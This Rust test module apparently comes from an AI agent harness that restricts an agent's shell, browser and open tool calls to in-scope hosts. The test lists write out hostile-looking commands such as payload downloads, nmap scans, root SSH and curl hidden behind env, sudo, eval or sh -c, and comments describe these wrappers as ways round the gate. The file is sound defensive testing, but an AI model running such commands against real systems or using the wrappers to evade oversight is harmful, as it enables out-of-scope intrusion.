    fn shell_network_segments_are_scope_checked() {
        let id = "shell-scope-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));

        for allowed in [
            "curl https://in-scope.test/api",
            "curl -sS -H 'Accept: application/json' https://in-scope.test/x -o out.json",
            "cargo test --lib",
            "git status",
            "rg --files",
        ] {
            assert!(
                enforce_call(
                    &ctx_for(id),
                    "bash",
                    &serde_json::json!({ "command": allowed })
                )
                .is_ok(),
                "expected allowed: {allowed}"
            );
        }

        for denied in [
            "curl https://evil.test/",
            "curl -s https://evil.test/a && curl https://in-scope.test/b",
            "wget -q https://evil.test/payload",
            "nmap -sV evil.test",
            "ssh root@evil.test",
            "echo hi; curl https://evil.test",
        ] {
            let error = enforce_call(
                &ctx_for(id),
                "bash",
                &serde_json::json!({ "command": denied }),
            )
            .expect_err(&format!("expected denial: {denied}"));
            assert!(
                error.contains("Engagement scope block"),
                "expected scope wording for {denied}: {error}"
            );
        }

        clear_session_scope(id);
    }

    /// A destination supplied through shell expansion is not verifiable at gate
    /// time. Treating "unknown" as allowed would make `curl "$TARGET"` a reliable
    /// bypass, so it must be refused with actionable wording.
    #[test]
    fn shell_dynamic_destination_fails_closed() {
        let id = "shell-dynamic-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));
        for command in [
            r#"curl "$TARGET""#,
            "curl ${TARGET}",
            "curl $(cat target.txt)",
        ] {
            let error = enforce_call(
                &ctx_for(id),
                "bash",
                &serde_json::json!({ "command": command }),
            )
            .expect_err(command);
            assert!(
                error.contains("only known when the shell expands it"),
                "{command}: {error}"
            );
        }
        clear_session_scope(id);
    }

    /// Local command segments that merely *mention* a network program in an
    /// argument must not be denied: `grep curl notes.md` calls nothing.
    #[test]
    fn shell_program_must_be_the_segment_program() {
        let id = "shell-program-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));
        for command in [
            "grep -rn curl docs/",
            "echo 'curl https://evil.test'",
            "rg 'nmap -sV' src/",
        ] {
            assert!(
                enforce_call(
                    &ctx_for(id),
                    "bash",
                    &serde_json::json!({ "command": command })
                )
                .is_ok(),
                "expected allowed: {command}"
            );
        }
        clear_session_scope(id);
    }

    /// Wrapper programs must not hide the network program they run.
    ///
    /// The segment's literal first word in every case below is a wrapper
    /// (`env`, `sudo`, `timeout`, `xargs`, `nohup`) or a shell (`sh`), none
    /// of which is in `SHELL_NETWORK_PROGRAMS`, so a gate that only reads
    /// the first word saw no network program at all and waved the segment
    /// through — the same unwrapping `alphacode_command_risk` already does
    /// for destructive verbs, applied here to network programs.
    #[test]
    fn wrapped_shell_network_programs_are_unwrapped() {
        for command in [
            "env curl https://evil.test/",
            "env FOO=1 BAR=2 curl -s https://evil.test/x",
            "sudo curl https://evil.test/",
            "sudo -u nobody curl https://evil.test/",
            "nohup curl https://evil.test/",
            "timeout 10 curl https://evil.test/",
            "xargs -I {} curl https://evil.test/",
            "xargs -n 1 curl https://evil.test/",
            "sh -c 'nuclei -u https://evil.test'",
            "sh -c 'curl -s https://evil.test'",
            "bash -lc 'wget -q https://evil.test/payload'",
        ] {
            let targets = shell_network_targets(command, None);
            assert!(
                targets.iter().any(|target| target.contains("evil.test")),
                "wrapped network program must expose its target: {command} -> {targets:?}"
            );
        }
        // Unwrapping must not invent targets: a wrapper around a local
        // program, and a shell script file (whose contents are not read),
        // name no network destination.
        for command in [
            "env echo https://evil.test",
            "timeout 5 cargo test",
            "sh build.sh",
        ] {
            assert!(
                shell_network_targets(command, None).is_empty(),
                "no network target expected: {command}"
            );
        }
    }

    /// Drift guard for the merged scope/risk tables. The wrapper, flag and
    /// shell tables live in `alphacode_command_risk` and this gate reads
    /// them from there — there is no local copy. This test iterates the
    /// shared tables themselves, so it fails if an entry is added there
    /// without being honoured here, or if a local table ever reappears and
    /// diverges: every entry must produce the unwrapping / re-parsing
    /// behaviour the risk gate's classification assumes.
    #[test]
    fn scope_gate_honours_every_shared_wrapper_and_shell_table_entry() {
        // Every wrapper in the shared table unwraps here too, exposing the
        // network program underneath.
        for wrapper in WRAPPER_COMMANDS {
            let command = format!("{wrapper} curl https://evil.test/");
            let targets = shell_network_targets(&command, None);
            assert!(
                targets.iter().any(|target| target.contains("evil.test")),
                "shared wrapper {wrapper} must unwrap in the scope gate: {command} -> {targets:?}"
            );
        }
        // Every value-taking wrapper flag in the shared table is consumed
        // together with its value; otherwise the value would be mistaken
        // for the wrapped program and the real one never classified.
        for flag in WRAPPER_FLAGS_WITH_VALUES {
            let command = format!("sudo {flag} somevalue curl https://evil.test/");
            let targets = shell_network_targets(&command, None);
            assert!(
                targets.iter().any(|target| target.contains("evil.test")),
                "shared wrapper flag {flag} must consume its value: {command} -> {targets:?}"
            );
        }
        // Every shell in the shared table has its inline script re-parsed,
        // except `source`, which runs a file (there is no inline script).
        for shell in SHELL_COMMANDS {
            assert_eq!(
                is_shell_script_program(shell),
                *shell != "source",
                "script-program view must track the shared shell table: {shell}"
            );
            if *shell == "source" {
                continue;
            }
            let command = if *shell == "eval" {
                "eval curl https://evil.test/".to_string()
            } else {
                format!("{shell} -c 'curl https://evil.test/'")
            };
            let targets = shell_network_targets(&command, None);
            assert!(
                targets.iter().any(|target| target.contains("evil.test")),
                "shared shell {shell} must have its inline script re-parsed: {command} -> {targets:?}"
            );
        }
        // A program in neither shared table is neither a wrapper nor a
        // script program here.
        assert!(!is_shell_script_program("curl"));
        assert!(!is_shell_script_program("source"));
        assert!(
            shell_network_targets("source build.sh", None).is_empty(),
            "sourcing a file names no network destination"
        );
    }

    /// `env curl <out-of-scope>` through the full gate: the wrapper is the
    /// cheapest `bash` spelling of a scope bypass, so it must be refused
    /// exactly like a bare `curl` to the same host.
    #[test]
    fn env_wrapped_curl_is_scope_checked() {
        let id = "shell-env-wrap-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));
        for denied in [
            "env curl https://evil.test/",
            "env FOO=1 curl https://evil.test/",
        ] {
            let error = enforce_call(
                &ctx_for(id),
                "bash",
                &serde_json::json!({ "command": denied }),
            )
            .expect_err(denied);
            assert!(
                error.contains("Engagement scope block"),
                "{denied}: {error}"
            );
        }
        assert!(
            enforce_call(
                &ctx_for(id),
                "bash",
                &serde_json::json!({ "command": "env curl https://in-scope.test/" })
            )
            .is_ok()
        );
        clear_session_scope(id);
    }

    /// `sh -c 'nuclei ...'` through the full gate: the destination lives
    /// inside the quoted script, so the gate must re-parse the script
    /// rather than classifying the segment by its outer program (`sh`).
    #[test]
    fn sh_c_nuclei_is_scope_checked() {
        let id = "shell-sh-c-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));
        let error = enforce_call(
            &ctx_for(id),
            "bash",
            &serde_json::json!({ "command": "sh -c 'nuclei -u https://evil.test'" }),
        )
        .expect_err("a scanner inside `sh -c` must be scope-checked");
        assert!(error.contains("Engagement scope block"), "{error}");
        assert!(
            enforce_call(
                &ctx_for(id),
                "bash",
                &serde_json::json!({ "command": "sh -c 'nuclei -u https://in-scope.test'" })
            )
            .is_ok()
        );
        clear_session_scope(id);
    }

    /// The remaining wrapper spellings through the full gate: `sudo`,
    /// `xargs`, `nohup`, `timeout`, `time` and `eval` must expose the wrapped
    /// network program's target exactly like `env` and `sh -c` do. The
    /// target-extraction unit test covers the spelling list; this covers
    /// the admission decision for each wrapper family.
    #[test]
    fn remaining_wrappers_are_scope_checked() {
        let id = "shell-remaining-wrappers-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));
        for denied in [
            "sudo curl https://evil.test/",
            "sudo -u nobody curl https://evil.test/",
            "xargs -n 1 curl https://evil.test/",
            "nohup curl https://evil.test/",
            "timeout 10 curl https://evil.test/",
            "time curl https://evil.test/",
            "eval 'curl https://evil.test/'",
            "eval curl https://evil.test/",
        ] {
            let error = enforce_call(
                &ctx_for(id),
                "bash",
                &serde_json::json!({ "command": denied }),
            )
            .expect_err(denied);
            assert!(
                error.contains("Engagement scope block"),
                "{denied}: {error}"
            );
        }
        for allowed in [
            "sudo curl https://in-scope.test/",
            "eval 'curl https://in-scope.test/'",
        ] {
            assert!(
                enforce_call(
                    &ctx_for(id),
                    "bash",
                    &serde_json::json!({ "command": allowed }),
                )
                .is_ok(),
                "{allowed} must be admitted"
            );
        }
        clear_session_scope(id);
    }

    /// Regression for the decision-cache cliff: filling the cache and then
    /// caching one more decision used to `clear()` the whole map, discarding
    /// every verdict at once. Overflow must evict at most one prior entry,
    /// and the bound must still hold exactly.
    #[test]
    fn decision_cache_overflow_evicts_one_entry_not_the_whole_cache() {
        let id = "cache-eviction-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        for index in 0..MAX_CACHED_DECISIONS {
            cache_decision(
                id,
                format!("host{index}.example.com"),
                ScopeDecision::Pending,
            );
        }
        cache_decision(
            id,
            "one-more.example.com".to_string(),
            ScopeDecision::Pending,
        );

        let scopes = SESSION_SCOPES.read().unwrap_or_else(|p| p.into_inner());
        let state = scopes.get(id).expect("session state");
        assert_eq!(
            state.decisions.len(),
            MAX_CACHED_DECISIONS,
            "the cache bound must still hold exactly"
        );
        assert!(state.decisions.contains_key("one-more.example.com"));
        let surviving = (0..MAX_CACHED_DECISIONS)
            .filter(|index| {
                state
                    .decisions
                    .contains_key(&format!("host{index}.example.com"))
            })
            .count();
        assert!(
            surviving >= MAX_CACHED_DECISIONS - 1,
            "overflow must evict at most one prior entry; only {surviving} survived"
        );
        drop(scopes);
        clear_session_scope(id);
    }

    /// Browser navigation and `open` also reach the network, and were absent from
    /// the network-tool class. They are now gated on their `url`/`target`.
    #[test]
    fn browser_and_open_destinations_are_gated() {
        let id = "browser-scope-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));

        assert!(
            enforce_call(
                &ctx_for(id),
                "browser",
                &serde_json::json!({"action": "open", "url": "https://in-scope.test/a"})
            )
            .is_ok()
        );
        assert!(
            enforce_call(
                &ctx_for(id),
                "browser",
                &serde_json::json!({"action": "open", "url": "https://evil.test/a"})
            )
            .is_err()
        );
        assert!(
            enforce_call(
                &ctx_for(id),
                "open",
                &serde_json::json!({"action": "open", "target": "https://evil.test/"})
            )
            .is_err()
        );
        // Local targets and non-network schemes open nothing remotely and must
        // not be refused: `open` is also the operator's file/folder viewer.
        for local in [
            serde_json::json!({"action": "open", "target": "./report.pdf"}),
            serde_json::json!({"action": "reveal", "target": "C:/work/notes"}),
            serde_json::json!({"action": "open", "target": "file:///tmp/report.html"}),
            serde_json::json!({"action": "open", "target": "mailto:someone@example.test"}),
        ] {
            assert!(
                enforce_call(&ctx_for(id), "open", &local).is_ok(),
                "local open target must not be scope-gated: {local}"
            );
        }
        // A browser action that carries no URL (snapshot, list_tabs) is local
        // browser control and must not be gated either.
        assert!(
            enforce_call(
                &ctx_for(id),
                "browser",
                &serde_json::json!({"action": "snapshot"})
            )
            .is_ok()
        );
        clear_session_scope(id);
    }

    /// `max_rate_rps` must hold for *concurrent* callers, not only serial ones.
    ///
    /// The previous implementation read "when was the last call admitted" and
    /// slept outside the lock. N concurrent callers read the same timestamp and
    /// were admitted together, producing the exact burst the policy forbids.
    #[tokio::test]
    async fn declared_rate_limit_holds_for_concurrent_admissions() {
        let _serial = ADMISSION_TEST_LOCK.lock().await;
        let id = "rate-concurrency-test";
        // 2 req/s keeps the test short while still being measurable.
        let mut limited = policy(&["example.com"], &[], true);
        limited.max_rate_rps = 2;
        set_session_scope(id, Some(limited));

        let started = std::time::Instant::now();
        let admissions = (0..3).map(|_| {
            let id = id.to_string();
            tokio::spawn(async move { acquire_network_permit(&id, "httpx").await })
        });
        for admission in admissions {
            // Drop each permit as soon as it is granted: this test measures
            // admission *spacing*, and holding permits for its duration would
            // perturb every other admission test in the process.
            drop(admission.await.expect("admission task"));
        }
        let elapsed = started.elapsed();

        // Three admissions at 2 req/s must span at least two intervals (~1s).
        assert!(
            elapsed >= std::time::Duration::from_millis(900),
            "concurrent admissions must be paced, not batched; got {elapsed:?}"
        );

        clear_session_scope(id);
    }
}
